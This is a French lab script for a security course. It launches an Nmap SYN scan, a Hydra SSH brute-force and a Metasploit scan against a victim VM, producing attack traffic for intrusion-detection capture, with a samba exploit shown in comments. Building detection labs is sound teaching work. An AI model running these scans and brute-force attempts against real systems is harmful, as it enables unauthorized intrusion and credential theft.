#!/usr/bin/env bash
# =============================================================================
# TP6 - Étape 2 : Génération d'attaques contre la VM victime
# -----------------------------------------------------------------------------
# À lancer depuis la VM ATTAQUANTE (Kali) PENDANT que la VM de monitoring
# capture (démarrez d'abord 03_capture_attack.sh ci-dessous, ou relancez
# dumpcap+zeek en parallèle).
#
#   !!! LABO ISOLÉ UNIQUEMENT !!!
#   N'exécutez ceci que contre VOS propres machines dans le réseau de test.
# =============================================================================
set -uo pipefail

VICTIM="${VICTIM:-192.168.56.20}"   # VM victime (réutilisée de TP5)
USERLIST="${USERLIST:-./wordlists/users.txt}"
PASSLIST="${PASSLIST:-./wordlists/passwords.txt}"

echo "========================================================================"
echo " TP6 - Génération d'attaques vers $VICTIM (labo isolé)"
echo "========================================================================"

# --- 2.1  Scan de ports Nmap -------------------------------------------------
# -sS : SYN scan, -sV : détection de versions, -T4 : rapide.
# Un scan génère beaucoup de SYN vers des ports variés -> signature "port scan".
echo "[*] 2.1  Nmap scan..."
nmap -sS -sV -T4 -p 1-1024 "$VICTIM" -oN results/nmap_scan.txt

# --- 2.2  Brute-force SSH avec Hydra ----------------------------------------
# Génère de nombreuses tentatives de login SSH échouées en peu de temps
# -> signature "SSH brute force" + anomalie comportementale (failed logins/min).
echo "[*] 2.2  Hydra SSH brute-force..."
hydra -L "$USERLIST" -P "$PASSLIST" -t 4 -f -o results/hydra_ssh.txt \
      ssh://"$VICTIM"

# --- 2.3  Tentative d'exploit Metasploit ------------------------------------
# Réutilise une cible vulnérable de TP5 (ex: service vsftpd/Samba/EternalBlue
# selon votre VM victime). Exemple ci-dessous = scanner + exploit générique.
echo "[*] 2.3  Metasploit exploit attempt..."
cat > /tmp/tp6_msf.rc <<EOF
setg RHOSTS $VICTIM
use auxiliary/scanner/smb/smb_version
run
# Exemple d'exploit (adapter à la cible réelle de TP5) :
# use exploit/multi/samba/usermap_script
# set RHOSTS $VICTIM
# set LHOST 192.168.56.10
# exploit -z
exit
EOF
msfconsole -q -r /tmp/tp6_msf.rc | tee results/msf_attempt.txt

echo "[+] Attaques terminées. Arrêtez la capture et traitez les logs."
